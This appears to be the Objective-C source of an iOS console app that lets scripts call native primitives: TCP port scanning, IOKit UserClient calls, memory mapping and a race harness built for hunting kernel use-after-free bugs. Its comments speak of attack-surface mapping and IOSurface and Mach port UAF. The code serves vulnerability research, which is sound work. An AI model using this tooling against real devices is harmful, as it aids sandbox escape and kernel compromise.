#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <xpc/xpc.h>
#import <dispatch/dispatch.h>
#import <CoreFoundation/CoreFoundation.h>
#import <mach/mach.h>
#import <mach-o/getsect.h>
#import <mach-o/ldsyms.h>
#import <string.h>
#import <errno.h>
#import <stdlib.h>
#import <JavaScriptCore/JavaScriptCore.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <fcntl.h>
#import <Security/Security.h>
#import <IOKit/IOKitLib.h>
#import <sys/sysctl.h>
#import <mach/mach_time.h>
#import <ptrauth.h>                    // V2.6.6：callPtr 返回值剥 PAC 签名后保活
#import <dlfcn.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <spawn.h>
#import <sys/wait.h>
#import <unistd.h>
#import <execinfo.h>
#import <signal.h>
#import <setjmp.h>
#import <pthread.h>
#import <stdatomic.h>
#import <sched.h>
#import <ifaddrs.h>          // V2.4.13 环境页/网络：枚举接口 IP（含个人热点 bridge100）
#import "AutorunServer.h"
#import "KeepAlive.h"
#import "LiveActivityBridge.h"
#import "RemoteLiveActivityBridge.h"   // 远程连接实时活动（灵动岛）桥：rmtHandleMessage/rmtTeardown 驱动
#import "RyExec.h"
#import "RYPermLog.h"
#import "MainShell.h"
#import "RyShellBridge.h"
#import "RYMetaPrimitives.h"      // V2.6.0：系统级元原语
#import "RYMetaRuntime.h"         // V2.6.0：运行时元原语
#import "RYResourcePack.h"        // V2.6.0：资源包系统
#import "RYResourcePackVC.h"      // V2.6.1：资源包 UI
#import "RYUpdateUI.h"            // V2.6.3：软件更新检查 / 横幅
#import "RYBridgeExtras.h"         // V2.6.4：回调 trampoline + PAC 对象句柄
#import "RYMetricApp.h"            // V2.6.8：MetricMeasurement dylib 宿主集成
@import UniformTypeIdentifiers;   // V2.5.0：dylib 文件选择器
// iOS SDK 不提供 IOSurface 的 umbrella 头(IOSurface.h 是 macOS 布局)，
// 这里自前向声明用到的 C API；符号仍由 IOSurface.framework 链接时提供(project.yml 已 -framework IOSurface)。
typedef struct __IOSurface *IOSurfaceRef;
extern IOSurfaceRef IOSurfaceCreate(CFDictionaryRef properties);
extern size_t IOSurfaceGetWidth(IOSurfaceRef buffer);
extern size_t IOSurfaceGetHeight(IOSurfaceRef buffer);
extern size_t IOSurfaceGetAllocSize(IOSurfaceRef buffer);
extern void *IOSurfaceGetBaseAddress(IOSurfaceRef buffer);
// 框架层 UAF 驱动所需 (A1 乙路线): 创建后可持久持有 + 操作属性 + 释放竞态
extern IOSurfaceID IOSurfaceGetID(IOSurfaceRef buffer);
extern void IOSurfaceSetValue(IOSurfaceRef buffer, CFStringRef key, CFTypeRef value);
extern CFTypeRef IOSurfaceCopyValue(IOSurfaceRef buffer, CFStringRef key);
extern IOSurfaceRef IOSurfaceLookup(IOSurfaceID csid);
// V2.4.27 WS1 追加声明。注意：iOS 26.5 SDK 的 IOSurfaceRef.h 经
// UIKit→CoreImage→CoreVideo 链已自动可见（build67 实证：Lock/Unlock 的 extern
// 与 SDK 原型冲突报错）——Lock/Unlock 直接用 SDK 原型，不重复声明；
// iOS 的 IOSurfaceUnlock 与 macOS 不同：kern_return_t IOSurfaceUnlock(ref, options, seed*)。
// 下面两个 Getter SDK 未见导出声明，保留 extern（签名与 SDK 惯例一致，不冲突）：
extern size_t IOSurfaceGetBytesPerRow(IOSurfaceRef buffer);
extern size_t IOSurfaceGetBytesPerElement(IOSurfaceRef buffer);

// bootstrap_look_up 手动声明（app target 不公开 <servers/bootstrap.h>）
extern kern_return_t bootstrap_look_up(mach_port_t bp, const char *name, mach_port_t *sp);
#define BOOTSTRAP_SUCCESS 0

// ============================================================
//  RyConsole — 侧载一次、免重签跑代码的控制台
//   · 输入页：代码框 + 「执行」按钮
//   · 输出页：执行结果/输出 + 左上「返回」
//   · 引擎：JavaScriptCore（iOS 内置，免费签可跑）
//   · 桥接原生能力：runCommand / 文件IO / XPC 探测与 fuzz
// ============================================================

static mach_port_t lookUp(const char *name) {
    mach_port_t bp = MACH_PORT_NULL;
    task_get_bootstrap_port(mach_task_self(), &bp);
    mach_port_t sp = MACH_PORT_NULL;
    if (bootstrap_look_up(bp, name, &sp) != BOOTSTRAP_SUCCESS) return MACH_PORT_NULL;
    return sp;
}

static BOOL bridgeIsEnabled(NSString *name);
static NSString *loadEngineSource(void);
static void installPrimitives(JSContext *ctx);
// ---- Stage2 竞态 harness（RACE_plan_v2 · 方案A）前向声明（实现在本文件后部）----
static NSString *raceThreadSpawnNative(NSString *body, NSNumber *nw);
static NSString *raceThreadJoinNative(NSNumber *timeoutMs, NSNumber *batchId);
static NSString *raceThreadBatchesNative(void);
static NSString *memWriteNative(NSString *addrHex, id data);
static NSString *raceBarrierNative(NSNumber *n);
static NSString *raceProgressNative(NSDictionary *obj);
static NSString *raceSharedSetNative(NSString *key, id val);
static NSString *raceSharedGetNative(NSString *key);
// ---- V2.4.5 扩展：原子槽 / 自动多轮 ----
static NSString *raceSlotSetNative(NSNumber *idx, id val);
static NSString *raceSlotGetNative(NSNumber *idx);
static NSString *raceAtomicAddNative(NSNumber *idx, id delta);
static NSString *raceAtomicCasNative(NSNumber *idx, id expect, id swap);
static NSString *raceRoundsNative(NSString *body, NSNumber *nw, NSNumber *rounds, NSNumber *timeoutMs);

// ---- Stage2 竞态 harness 共享状态（★ 必须在 installPrimitives 之前：注册块引用 gRaceStop）----
static atomic_int gRaceStop = 0;   // 协作停止标志（全局）
static atomic_int gRBCount = 0;    // raceBarrier 计数（★ 全局单份：多批次并发时仅供单批使用）
static atomic_int gRBGen = 0;      // raceBarrier 代际（sense-reversing）
static pthread_mutex_t gSharedLock = PTHREAD_MUTEX_INITIALIZER;
static NSMutableDictionary *gSharedMap = nil;

// ---- V2.4.9 批次注册表：threadSpawn 每次产生一个批次，threadJoin 可按批/全量收割 ----
//   （修复：旧版 threadJoin 只 join 最后一次 spawn 的批次，更早批次结果直接丢失）
//   · 每批独立起跑闸（mutex+cond + ready/target/go），互不干扰；
//   · join 收割完一批即回收槽位（销毁同步对象），8 个槽循环复用；
//   · spawn 失败的槽位立即标记 done（spawn-failed JSON），保证批次必然可收割、不泄漏；
//   · spawn 后不 join 的批次一直占槽 → 第 9 次 spawn 报错提示先 join（纪律而非 bug）。
#define RY_RACE_MAXBATCH 8
#define RY_RACE_MAXW     8
typedef struct {
    int used;                       // 槽位在用
    int joined;                     // 已收割（冗余，= !used 时销毁完同步对象）
    int id;                         // 批次号（全seq，汇报/按批 join 用）
    int n;
    atomic_int ready, target, go;   // 起跑闸（每批独立）
    pthread_mutex_t gateLock;
    pthread_cond_t  gateCond;
    int gateInited;
    atomic_int done[RY_RACE_MAXW], guarded[RY_RACE_MAXW], taken[RY_RACE_MAXW];
    NSString *results[RY_RACE_MAXW];
} RYRaceBatch;
static RYRaceBatch gBatches[RY_RACE_MAXBATCH];
static int gBatchSeq = 0;
static __thread int gTlsInWorker = 0;   // V2.4.12：当前线程是否 raceWorker（worker 内禁 threadJoin，防抢收批次表）
typedef struct { RYRaceBatch *b; int idx; __strong NSString *body; } RYRaceArg;
static _Atomic unsigned long long gRaceSlots[16];   // 共享原子槽（跨批次保留）
static NSString *RYAutorunRunCapture(NSString *code);   // Autorun: 独立 ctx 执行并捕获输出
static void RunCode(UIViewController *from, NSString *code);
static void (^gRunCompletion)(NSString *output);   // LocalSend Code 头设入：RunCode 执行结束后回传完整输出
static NSString *installIPANative(NSString *manifestUrl);
@interface OutputVC : UIViewController
@property (nonatomic, strong) UITextView *textView;
@end

// ===== 新增原生原语（一次性补齐；上层桥库可动态扩展，详见 bridge_*.js）=====
// 前向声明（这些函数在文件后方定义，供本区块调用）
static NSString *docsDir(void);
static NSArray<NSDictionary*> *allScripts(void);
static NSString *loadScriptByName(NSString *name);
static NSString *probeService(const char *name);

#pragma mark - TCP (BSD socket)
static NSData *dataFromHex(NSString *hex) {
    NSMutableData *d = [NSMutableData data];
    NSString *clean = [[hex stringByReplacingOccurrencesOfString:@" " withString:@""]
                       stringByReplacingOccurrencesOfString:@"\n" withString:@""];
    for (NSUInteger i=0; i+1<clean.length; i+=2) {
        unsigned int b=0;
        NSString *pair=[clean substringWithRange:NSMakeRange(i,2)];
        if ([[NSScanner scannerWithString:pair] scanHexInt:&b]) [d appendBytes:&b length:1];
    }
    return d;
}
// 返回 @"OPEN" / @"REFUSED" / @"TIMEOUT" / @"ERROR:..." ；sendHex 非空时额外发数据并收响应
static NSString *tcpProbe(NSString *host, int port, double timeoutSec, NSString *sendHex) {
    struct sockaddr_in addr; memset(&addr,0,sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    if (inet_pton(AF_INET, [host UTF8String], &addr.sin_addr) != 1) return @"ERROR:badhost";
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return @"ERROR:socket";
    fcntl(fd, F_SETFL, O_NONBLOCK);
    int r = connect(fd, (struct sockaddr*)&addr, sizeof(addr));
    if (r != 0 && errno != EINPROGRESS) { close(fd); return @"REFUSED"; }
    if (r != 0) {
        fd_set wfds; struct timeval tv;
        tv.tv_sec=(int)timeoutSec; tv.tv_usec=(int)((timeoutSec-(int)timeoutSec)*1e6);
        FD_ZERO(&wfds); FD_SET(fd,&wfds);
        int sel = select(fd+1, NULL, &wfds, NULL, &tv);
        if (sel <= 0) { close(fd); return @"TIMEOUT"; }
        int err=0; socklen_t len=sizeof(err);
        getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &len);
        if (err != 0) { close(fd); return @"REFUSED"; }
    }
    if (sendHex == nil) { close(fd); return @"OPEN"; }
    NSData *payload = dataFromHex(sendHex);
    if (payload.length) send(fd, [payload bytes], [payload length], 0);
    NSMutableData *resp=[NSMutableData data];
    char buf[4096];
    double remain = timeoutSec;
    while (remain > 0) {
        fd_set rfds; struct timeval rtv;
        rtv.tv_sec=(int)remain; rtv.tv_usec=(int)((remain-(int)remain)*1e6);
        FD_ZERO(&rfds); FD_SET(fd,&rfds);
        int sel = select(fd+1, &rfds, NULL, NULL, &rtv);
        if (sel <= 0) break;
        ssize_t n = recv(fd, buf, sizeof(buf), 0);
        if (n <= 0) break;
        [resp appendBytes:buf length:n];
        remain -= 0.05;
    }
    close(fd);
    NSString *ascii = [[NSString alloc] initWithData:resp encoding:NSUTF8StringEncoding];
    if (ascii) return ascii;
    NSMutableString *hex=[NSMutableString stringWithString:@"HEX:"];
    const unsigned char *b=resp.bytes;
    for (NSUInteger i=0;i<resp.length;i++) [hex appendFormat:@"%02x", b[i]];
    return hex;
}
static NSString *tcpScanRange(NSString *host, int start, int end) {
    NSMutableArray *open=[NSMutableArray array];
    for (int p=start; p<=end; p++) {
        NSString *r = tcpProbe(host, p, 0.05, nil);
        if ([r isEqualToString:@"OPEN"]) [open addObject:@(p)];
    }
    return open.count==0 ? @"OPEN:none" : [@"OPEN:" stringByAppendingString:[open componentsJoinedByString:@","]];
}

#pragma mark - URL scheme
static NSString *canOpenURLStr(NSString *scheme) {
    NSURL *u = [NSURL URLWithString:scheme];
    if (!u) return @"NO";
    if ([[NSThread currentThread] isMainThread]) {
        return [[UIApplication sharedApplication] canOpenURL:u] ? @"YES" : @"NO";
    }
    __block BOOL res=NO;
    dispatch_sync(dispatch_get_main_queue(), ^{
        res = [[UIApplication sharedApplication] canOpenURL:u];
    });
    return res?@"YES":@"NO";
}
static NSString *openURLStr(NSString *url) {
    NSURL *u = [NSURL URLWithString:url];
    if (!u) return @"ERROR:bad-url";
    void (^call)(void) = ^{
        [[UIApplication sharedApplication] openURL:u options:@{} completionHandler:nil];
    };
    if ([[NSThread currentThread] isMainThread]) call();
    else dispatch_sync(dispatch_get_main_queue(), call);
    return @"YES";
}
// 触发 OTA 无线安装（itms-services://）。manifest 必须 HTTPS（LocalSend 服务端已配受信任的自签 CA）。
static NSString *installIPANative(NSString *manifestUrl) {
    if (!manifestUrl || ![manifestUrl hasPrefix:@"http"]) return @"ERROR:bad-url";
    NSString *enc = [manifestUrl stringByAddingPercentEncodingWithAllowedCharacters:[NSCharacterSet URLQueryAllowedCharacterSet]];
    NSString *scheme = [NSString stringWithFormat:@"itms-services://?action=download-manifest&url=%@", enc];
    return openURLStr(scheme);
}

#pragma mark - Pasteboard
static NSString *getPasteboardStr(void) { return [UIPasteboard generalPasteboard].string ?: @""; }
static NSString *setPasteboardStr(NSString *s) { [UIPasteboard generalPasteboard].string = s?:@""; return @"ok"; }

#pragma mark - Identity / entitlements
static NSString *appInfoStr(void) {
    UIDevice *d=[UIDevice currentDevice];
    NSBundle *b=[NSBundle mainBundle];
    NSMutableString *s=[NSMutableString string];
    [s appendFormat:@"system: %@ %@\n", d.systemName, d.systemVersion];
    [s appendFormat:@"device: %@ (%@)\n", d.model, d.userInterfaceIdiom==UIUserInterfaceIdiomPad?@"pad":@"phone"];
    [s appendFormat:@"name: %@\n", d.name];
    [s appendFormat:@"bundleID: %@\n", b.bundleIdentifier];
    [s appendFormat:@"appVersion: %@\n", [b objectForInfoDictionaryKey:@"CFBundleShortVersionString"]];
    [s appendFormat:@"exec: %@\n", [b executablePath]];
    [s appendFormat:@"docDir: %@\n", docsDir()];
    return s;
}
static int getPidInt(void) { return (int)getpid(); }

#pragma mark - Bug6: 自解释错误（格式与 memRead 一致: "[<桥名> error] 参数名 + 合法范围"）
// 目标：桥失败时，调用方（人或 AI）只看返回串就能改对参数，不必读源码猜签名。
// 动因：iokitMap 曾对所有形态只回 {"ret":-536870206}（kIOReturnBadArgument），
//       完全无法推断该传什么 —— 与 memRead 的自解释风格形成鲜明对比。
static NSString *ryPrimErr(NSString *prim, NSString *why) {
    return [NSString stringWithFormat:@"[%@ error] %@", prim, why ?: @"unknown"];
}

// errno → 名称 + 人话（sysctl / 文件类桥共用）
static NSString *ryErrnoName(int e) {
    switch (e) {
        case ENOENT: return @"ENOENT 无此名字";
        case EPERM:  return @"EPERM 权限不足（沙盒拒绝）";
        case EACCES: return @"EACCES 拒绝访问";
        case EINVAL: return @"EINVAL 名字或参数非法";
        case EIO:    return @"EIO 底层 IO 错误";
        case ENOMEM: return @"ENOMEM 内存不足";
        case ENOTDIR:return @"ENOTDIR 路径中有非目录";
        case EISDIR: return @"EISDIR 目标是目录";
        default:     return nil;
    }
}

// 句柄体检：把"连接已失效"与"参数形状不对"分开，避免两者都糊成 kIOReturnBadArgument
static NSString *ryConnProblem(long conn) {
    if (conn <= 0)
        return [NSString stringWithFormat:
                @"conn must be a handle from iokitOpen() (>0), got %ld；先 jbProbeIOKit('IOSurfaceRoot') 拿句柄", conn];
    mach_port_type_t pt = 0;
    if (mach_port_type(mach_task_self(), (mach_port_name_t)conn, &pt) != KERN_SUCCESS || pt == 0)
        return [NSString stringWithFormat:
                @"conn %ld 不是有效的 Mach send right（已 iokitClose，或服务被回收）", conn];
    return nil;
}

// ===== V3 决定性原语: 打开/调用/映射/关闭/枚举 IOKit UserClient =====
// iokitOpen: 返回 io_connect_t (>0 成功)；失败返回负值：
//   -2 = 服务类不存在(名错)   -3 = 类名为空(参数错)   -9999 = 原生抛异常
//   其它负值 = IOServiceOpen 的 kr（如 0xe00002e2 → -536870174 kIOReturnNotPermitted = 沙盒门禁）
//   沙盒无对应 entitlement 时 IOServiceOpen 返回 kIOReturnNotPermitted；若该 UserClient 的 newUserClient
//   不查 entitlement(如静态审计点名的 VCPDRM)，沙盒 App 将得到 >=0 的 conn —— 这正是 V3 要证实/证伪的。
static long iokitOpenNative(NSString *className, int type) {
    if (![className isKindOfClass:[NSString class]] || className.length == 0) return -3;
    @try {
        io_service_t svc = IOServiceGetMatchingService(MACH_PORT_NULL,
                                                        IOServiceMatching([className UTF8String]));
        if (svc == IO_OBJECT_NULL) return -2;
        io_connect_t conn = IO_OBJECT_NULL;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), (uint32_t)type, &conn);
        IOObjectRelease(svc);
        if (kr == KERN_SUCCESS) return (long)conn;
        return (long)kr;
    } @catch (NSException *e) {
        return -9999;
    }
}

// IOConnectCallMethod 封装。inputs: NSArray<NSNumber> (最多16个uint64)；返回 {ret:kr, outputs:[...], ok, error?}
// Bug6：conn 先体检；inputs 里非数字项会被丢弃并在 note 里点名（旧版把它们当占位槽，形状静默变宽）
static NSDictionary *iokitCallNative(long conn, uint32_t selector, NSArray *inputs) {
    NSString *bad = ryConnProblem(conn);
    if (bad) {
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO,
                 @"error":ryPrimErr(@"iokitCall", bad),
                 @"hint":@"iokitCall(conn, selector, inputs): conn = iokitOpen() 句柄；selector = uint32；inputs = 数字数组(≤16)"};
    }
    if (inputs != nil && ![inputs isKindOfClass:[NSArray class]])
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO,
                 @"error":ryPrimErr(@"iokitCall", @"inputs must be an array of numbers (可省略/空数组)")};
    uint64_t in[16] = {0}; uint32_t inCnt = 0; NSUInteger dropped = 0, overflow = 0;
    if ([inputs isKindOfClass:[NSArray class]]) {
        for (NSUInteger i = 0; i < inputs.count; i++) {
            id v = inputs[i];
            if (![v isKindOfClass:[NSNumber class]]) { dropped++; continue; }
            if (inCnt >= 16) { overflow++; continue; }
            in[inCnt++] = [v unsignedLongLongValue];
        }
    }
    uint64_t out[16] = {0}; uint32_t outCnt = 16;
    kern_return_t kr = IOConnectCallMethod((io_connect_t)conn, selector, in, inCnt, NULL, 0, out, &outCnt, NULL, NULL);
    NSMutableArray *oa = [NSMutableArray arrayWithCapacity:outCnt];
    for (uint32_t i = 0; i < outCnt; i++) [oa addObject:@(out[i])];
    NSMutableDictionary *res = [@{@"ret":@((long)kr), @"outputs":oa, @"inCount":@(inCnt),
                                  @"ok":@(kr == KERN_SUCCESS)} mutableCopy];
    if (dropped || overflow)
        res[@"note"] = [NSString stringWithFormat:@"inputs 有 %lu 个非数字项被忽略%s（标量输入上限 16）",
                        (unsigned long)dropped, overflow ? "，并有超出 16 的项被丢弃" : ""];
    return res;
}

// IOConnectCallMethod 封装（struct 变体）：在标量输入基础上额外接受 inputStruct 字节块，
// 返回标量输出 + struct 输出（base64）。这是 V3 (b) 的关键 —— 旧版 iokitCallNative 把
// inputStruct/OOL 实参传 NULL，打不动需要 OSData/结构化输入的 IOExternalMethod 方法。
static NSDictionary *iokitCallStructNative(long conn, uint32_t selector, NSArray *scalarInputs, NSData *structInput, NSUInteger outStructSize) {
    NSString *bad = ryConnProblem(conn);
    if (bad) {
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO, @"outStructSize":@0,
                 @"error":ryPrimErr(@"iokitCallStruct", bad),
                 @"hint":@"iokitCallStruct(conn, selector, scalarInputs, structB64, outSize): outSize 合法范围 1..65536（0/超界会被按 4096 兜底）"};
    }
    NSMutableArray *notes = [NSMutableArray array];
    uint64_t in[16] = {0}; uint32_t inCnt = 0; NSUInteger dropped = 0;
    if (scalarInputs != nil && ![scalarInputs isKindOfClass:[NSArray class]])
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO, @"outStructSize":@0,
                 @"error":ryPrimErr(@"iokitCallStruct", @"scalarInputs must be an array of numbers (可省略)")};
    if ([scalarInputs isKindOfClass:[NSArray class]]) {
        for (NSUInteger i = 0; i < scalarInputs.count; i++) {
            id v = scalarInputs[i];
            if (![v isKindOfClass:[NSNumber class]]) { dropped++; continue; }
            if (inCnt >= 16) { dropped++; continue; }
            in[inCnt++] = [v unsignedLongLongValue];
        }
    }
    if (dropped) [notes addObject:[NSString stringWithFormat:@"scalarInputs 有 %lu 项被忽略（非数字 / 超过 16）", (unsigned long)dropped]];
    const void *inStruct = (structInput && structInput.length) ? structInput.bytes : NULL;
    size_t inStructSize = structInput ? structInput.length : 0;
    if (outStructSize == 0 || outStructSize > 65536) {
        [notes addObject:[NSString stringWithFormat:@"outSize 收到 %lu，超出合法范围 1..65536 → 已按 4096 兜底", (unsigned long)outStructSize]];
        outStructSize = 4096;
    }
    NSMutableData *outStruct = [NSMutableData dataWithLength:outStructSize];
    uint64_t out[16] = {0}; uint32_t outCnt = 16;
    size_t outStructUsed = outStructSize;
    kern_return_t kr = IOConnectCallMethod((io_connect_t)conn, selector,
        in, inCnt, inStruct, inStructSize,
        out, &outCnt, outStruct.mutableBytes, &outStructUsed);
    if (kr == kIOReturnNoSpace && outStructUsed > 0 && outStructUsed <= 65536) {
        // 内核要求更大的输出 struct 缓冲：按报告大小重试一次
        outStructSize = outStructUsed;
        outStruct = [NSMutableData dataWithLength:outStructSize];
        outStructUsed = outStructSize;
        kr = IOConnectCallMethod((io_connect_t)conn, selector,
            in, inCnt, inStruct, inStructSize,
            out, &outCnt, outStruct.mutableBytes, &outStructUsed);
    }
    NSMutableArray *oa = [NSMutableArray arrayWithCapacity:outCnt];
    for (uint32_t i = 0; i < outCnt; i++) [oa addObject:@(out[i])];
    NSMutableDictionary *res = [@{@"ret":@((long)kr), @"outputs":oa, @"ok":@(kr == KERN_SUCCESS)} mutableCopy];
    // 修复：仅 kr==kIOReturnSuccess 且确有输出字节时才回填 struct 输出，
    // 避免失败时把默认 4096 缓冲误报为"有输出"（测量噪声，会使 hasOutStruct 信号失真）
    if (kr == kIOReturnSuccess && outStructUsed > 0 && outStructUsed <= outStructSize) {
        NSData *real = [NSData dataWithBytes:outStruct.mutableBytes length:outStructUsed];
        res[@"outStruct"] = [real base64EncodedStringWithOptions:0];
        res[@"outStructSize"] = @((unsigned long long)outStructUsed);
    } else {
        res[@"outStructSize"] = @(0);
    }
    if (notes.count) res[@"note"] = [notes componentsJoinedByString:@";"];
    return res;
}

// V2.4.29：可控标量输出个数的 IOConnectCallMethod 封装 —— 根治 Bug：旧 iokitCall*/iokitCallPort
// 把 outCnt 硬编码 16，而内核派发器对 (scalarInputCount, structureInputSize, scalarOutputCount,
// structureOutputSize) 是【逐个精确相等】比对（非 >=）。绝大多数 IOUserClient 方法的 scalarOut 是
// 0/1/2/4，固定填 16 使第一道 scalarOutputCount 检查就挂，返回 kIOReturnBadArgument（0xe00002c2）。
// 这是历史上 WS3 真机 sel 0..15 全 0xe00002c2 的真因，不是内核门禁、也不是 selector 不存在。
// 本函数 scalarOutCount 是【期望值】（内核回写实际个数到 outCnt）；struct 输出仍用 outStructSize 缓冲。
// 形态与 iokitCallStruct 一致：{ret, outputs, ok, inCount, outCount, outStruct?, outStructSize, note?}
static NSDictionary *iokitCallExNative(long conn, uint32_t selector,
                                       NSArray *scalarInputs, NSData *structInput,
                                       NSUInteger scalarOutCount, NSUInteger outStructSize) {
    NSString *bad = ryConnProblem(conn);
    if (bad) {
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO, @"outStructSize":@0,
                 @"error":ryPrimErr(@"iokitCallEx", bad),
                 @"hint":@"iokitCallEx(conn, selector, scalarInputs, structB64, scalarOutCount, outSize): scalarOutCount=期望值(≤16)；outSize 合法 1..65536"};
    }
    NSMutableArray *notes = [NSMutableArray array];
    uint64_t in[16] = {0}; uint32_t inCnt = 0; NSUInteger dropped = 0;
    if (scalarInputs != nil && ![scalarInputs isKindOfClass:[NSArray class]])
        return @{@"ret":@((long)kIOReturnBadArgument), @"outputs":@[], @"ok":@NO, @"outStructSize":@0,
                 @"error":ryPrimErr(@"iokitCallEx", @"scalarInputs must be an array of numbers (可省略)")};
    if ([scalarInputs isKindOfClass:[NSArray class]]) {
        for (NSUInteger i = 0; i < scalarInputs.count; i++) {
            id v = scalarInputs[i];
            if (![v isKindOfClass:[NSNumber class]]) { dropped++; continue; }
            if (inCnt >= 16) { dropped++; continue; }
            in[inCnt++] = [v unsignedLongLongValue];
        }
    }
    if (dropped) [notes addObject:[NSString stringWithFormat:@"scalarInputs 有 %lu 项被忽略（非数字 / 超过 16）", (unsigned long)dropped]];
    const void *inStruct = (structInput && structInput.length) ? structInput.bytes : NULL;
    size_t inStructSize = structInput ? structInput.length : 0;

    if (scalarOutCount > 16) { scalarOutCount = 16; [notes addObject:@"scalarOutCount 超过 16 → 已截断到 16（内核侧上限）"]; }
    if (outStructSize > 65536) { outStructSize = 65536; [notes addObject:@"outSize 超过 65536 → 已截断到 65536"]; }
    if (outStructSize == 0) outStructSize = 4096;   // 纯标量输出（无 struct 输出）时给默认缓冲

    NSMutableData *outStruct = [NSMutableData dataWithLength:outStructSize];
    uint64_t out[16] = {0};
    uint32_t outCnt = (uint32_t)scalarOutCount;          // ★ 关键：初值 = 期望值，不再是 16
    size_t outStructUsed = outStructSize;

    kern_return_t kr = IOConnectCallMethod((io_connect_t)conn, selector,
        in, inCnt, inStruct, inStructSize,
        scalarOutCount ? out : NULL, &outCnt,
        outStruct.mutableBytes, &outStructUsed);

    if (kr == kIOReturnNoSpace && outStructUsed > 0 && outStructUsed <= 65536) {
        // 内核要求更大的输出 struct 缓冲：按报告大小重试一次
        outStructSize = outStructUsed;
        outStruct = [NSMutableData dataWithLength:outStructSize];
        outStructUsed = outStructSize;
        kr = IOConnectCallMethod((io_connect_t)conn, selector,
            in, inCnt, inStruct, inStructSize,
            scalarOutCount ? out : NULL, &outCnt,
            outStruct.mutableBytes, &outStructUsed);
    }
    NSMutableArray *oa = [NSMutableArray arrayWithCapacity:outCnt];
    for (uint32_t i = 0; i < outCnt; i++) [oa addObject:@(out[i])];
    NSMutableDictionary *res = [@{@"ret":@((long)kr), @"outputs":oa, @"ok":@(kr == KERN_SUCCESS),
                                  @"inCount":@(inCnt), @"outCount":@(outCnt)} mutableCopy];
    // 仅 kr==kIOReturnSuccess 且确有输出字节时才回填 struct 输出，避免失败时把默认 4096 缓冲误报
    if (kr == kIOReturnSuccess && outStructUsed > 0 && outStructUsed <= outStructSize) {
        NSData *real = [NSData dataWithBytes:outStruct.mutableBytes length:outStructUsed];
        res[@"outStruct"] = [real base64EncodedStringWithOptions:0];
        res[@"outStructSize"] = @((unsigned long long)outStructUsed);
    } else {
        res[@"outStructSize"] = @(0);
    }
    if (notes.count) res[@"note"] = [notes componentsJoinedByString:@";"];
    return res;
}

// 字节数组 <-> base64 互转（供 JS 侧构造 struct 输入 / 解析 struct 输出，避免 JS 做二进制 base64）
static NSString *bytesToB64(NSArray *bytes) {
    if (![bytes isKindOfClass:[NSArray class]]) return @"";
    NSMutableData *d = [NSMutableData dataWithCapacity:bytes.count];
    for (id b in bytes) {
        if ([b isKindOfClass:[NSNumber class]]) {
            uint8_t v = (uint8_t)[b unsignedIntValue];
            [d appendBytes:&v length:1];
        }
    }
    return [d base64EncodedStringWithOptions:0];
}
static NSArray *b64ToBytes(NSString *b64) {
    if (![b64 isKindOfClass:[NSString class]] || b64.length == 0) return @[];
    NSData *d = [[NSData alloc] initWithBase64EncodedString:b64 options:0];
    if (!d) return @[];
    NSMutableArray *a = [NSMutableArray arrayWithCapacity:d.length];
    const uint8_t *p = d.bytes;
    for (NSUInteger i = 0; i < d.length; i++) [a addObject:@(p[i])];
    return a;
}

// IOConnectMapMemory64 封装。成功: {ret:0, ok, addr, size}
// 失败: {ret:kr, ok:NO, error:"[iokitMap error] …", hint:"…"} —— 不再只回一个裸 kr
static NSDictionary *iokitMapNative(long conn, uint32_t memType) {
    NSString *bad = ryConnProblem(conn);
    if (bad) {
        return @{@"ret":@((long)kIOReturnBadArgument), @"ok":@NO,
                 @"error":ryPrimErr(@"iokitMap", bad),
                 @"hint":@"iokitMap(conn, memType): conn = iokitOpen() 的句柄(>0)；memType = uint32(常见 0..15)"};
    }
    mach_vm_address_t addr = 0; mach_vm_size_t size = 0;
    kern_return_t kr = IOConnectMapMemory64((io_connect_t)conn, memType, mach_task_self(), &addr, &size, kIOMapAnywhere);
    if (kr != KERN_SUCCESS) {
        return @{@"ret":@((long)kr), @"ok":@NO, @"conn":@(conn), @"memType":@(memType),
                 @"error":[NSString stringWithFormat:
                           @"[iokitMap error] IOConnectMapMemory64 kr=0x%08x (memType=%u 被拒)",
                           (uint32_t)kr, memType],
                 @"hint":@"该 UserClient 多半没为这个 memType 实现 clientMemoryForType；先跑 iokitMapTry(conn) 扫 0..15，"
                         @"全 BadArgument 就换路径（IOSurface 不必 map，直接 IOSurfaceGetBaseAddress）"};
    }
    return @{@"ret":@((long)kr), @"ok":@YES, @"addr":@((unsigned long long)addr),
             @"size":@((unsigned long long)size), @"memType":@(memType)};
}

static long iokitCloseNative(long conn) {
    return (long)IOServiceClose((io_connect_t)conn);
}

// 枚举 IORegistry (IOService plane, 递归) 中所有 IOKit 类，去重后返回类名数组。
// 这是 V3 的"全攻击面地图" —— 揭示沙盒用户态能看到的全部 UserClient 类。
static NSArray *iokitEnumNative(void) {
    io_registry_entry_t root = IORegistryGetRootEntry(MACH_PORT_NULL);
    if (root == IO_OBJECT_NULL) return @[];
    io_iterator_t iter = IO_OBJECT_NULL;
    kern_return_t kr = IORegistryEntryCreateIterator(root, kIOServicePlane, kIORegistryIterateRecursively, &iter);
    if (kr != KERN_SUCCESS) { IOObjectRelease(root); return @[]; }
    NSMutableSet *classes = [NSMutableSet set];
    io_registry_entry_t ent;
    while ((ent = IOIteratorNext(iter)) != IO_OBJECT_NULL) {
        io_name_t cls = {0};
        if (IOObjectGetClass(ent, cls) == KERN_SUCCESS && cls[0]) {
            [classes addObject:[NSString stringWithUTF8String:cls]];
        }
        IOObjectRelease(ent);
    }
    IOObjectRelease(iter);
    IOObjectRelease(root);
    return [classes allObjects];
}

#pragma mark - V2.4.20 Tier 3 原生 Mach 竞态桥（绕过 bridge_iokit 用户态体检，直打内核 UAF）
// 目标（RACE_plan_v2 §3 Tier 3）：mach_port 生命周期（ipc_port UAF）+ vm_map 并发（vm UAF）。
